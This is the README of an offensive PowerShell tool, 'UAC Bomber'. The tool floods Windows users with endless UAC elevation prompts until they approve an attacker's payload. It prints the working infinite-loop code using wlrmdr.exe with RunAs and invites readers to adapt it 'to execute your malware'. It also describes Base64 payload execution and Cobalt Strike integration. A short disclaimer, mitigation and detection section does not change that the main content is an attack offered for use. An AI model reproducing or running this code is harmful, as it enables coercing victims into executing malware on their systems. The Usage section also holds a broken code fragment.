# UAC Bomber

A PowerShell-based UAC bombing tool designed to persistently trigger User Account Control (UAC) prompts on Windows systems, creating a denial-of-service scenario that forces the victim to either execute the payload or face continuous UAC dialogs.

## ⚠️ Disclaimer

**This tool is for educational and authorized security testing purposes only. Misuse of this tool is strictly prohibited. The developers are not responsible for any damage or illegal activities conducted with this tool.**

## Overview

UAC Bomber exploits the Windows UAC mechanism by creating an infinite loop of UAC prompts that cannot be easily escaped. This technique currently has no known reliable mitigation and can effectively force users to execute payloads to break the loop.

## Features

- **Persistent UAC Bombing**: Creates an unstoppable loop of UAC dialogs
- **Base64 Payload Support**: Execute custom payloads encoded in Base64
- **Default CMD Fallback**: Opens command prompt if no custom payload specified
- **Stealth Operation**: Error handling prevents easy termination
- **SCShell Integration Ready**: Framework for beacon spawning capabilities

## Technical Details

### Payload Structure & use this to make your own payload to execute your malware
```powershell
try { throw "" } catch { 
    while ( -not $? ){
        try { 
            Start-Process wlrmdr.exe -ArgumentList "-s 3600 -f 0 -t _ -m _ -a 11 -u </path/to/file.exe>" -Verb RunAs 
        } catch { 
            Write-Error "" -ErrorAction SilentlyContinue 
        } 
    } 
}
```

### How It Works
1. The script initiates a try-catch block that always fails
2. Enters an infinite while loop that continues as long as errors occur
3. Repeatedly attempts to launch `wlrmdr.exe` with UAC elevation, i just showed 1 method you can add your own XD
4. Suppresses all error messages to prevent termination
5. Creates continuous UAC prompts until user intervention

## Installation

```bash
git clone https://github.com/jaytiwari05/PBOF/uacbomber.git
cd uacbomber
make
```
## For Cobalt Strike 
Load the cna file which i have provided in the project 

## Usage

### Basic Usage (Default CMD)
```powershell
uacbomber
```

### Custom Payload
```powershell
uacbomber <BASE64_Blob>
```


# Execute with encoded payload
uacbomber $encoded
```

## Payload Development

### Default Behavior
By default, UAC Bomber opens a command prompt:
```powershell
Start-Process cmd.exe
```

## Planned Features

- [ ] SCShell technique integration for beacon spawning
- [ ] Multiple UAC bypass methods
- [ ] Custom timing and delay options
- [ ] Enhanced stealth capabilities

## Mitigation

Currently, there is no known reliable mitigation for this attack vector. Potential workarounds include:

- Disabling UAC (not recommended)
- Using Group Policy to restrict PowerShell execution
- Implementing application whitelisting
- Monitoring for unusual wlrmdr.exe activity

## Detection

Security teams should monitor for:
- Excessive wlrmdr.exe process creation
- Multiple UAC prompts in quick succession
- PowerShell scripts with infinite loop patterns
- Unusual Base64 encoded command execution

## References

- [Technical Demonstration Video](https://drive.google.com/file/d/1p5chZEzT3FZ6IL0mJT3A-CWX2im_iEu4/view?usp=sharing)
- Windows UAC Mechanism Documentation
- PowerShell Security Best Practices

## Contributing

We welcome contributions to improve UAC Bomber:

1. Fork the repository
2. Create a feature branch
3. Commit your changes
4. Push to the branch
5. Open a Pull Request

## Legal Notice

This tool is intended for:
- Security researchers
- Penetration testers with proper authorization
- Educational purposes
- Defense testing in controlled environments

**Always ensure you have explicit permission before testing on any system.**

## Support

For issues and questions:
- Open an Issue on GitHub
- Check the Wiki for documentation
- Review existing closed issues

## License

This project is licensed under the MIT License - see the LICENSE file for details.

---

**Use Responsibly. Test Ethically. Secure Effectively.**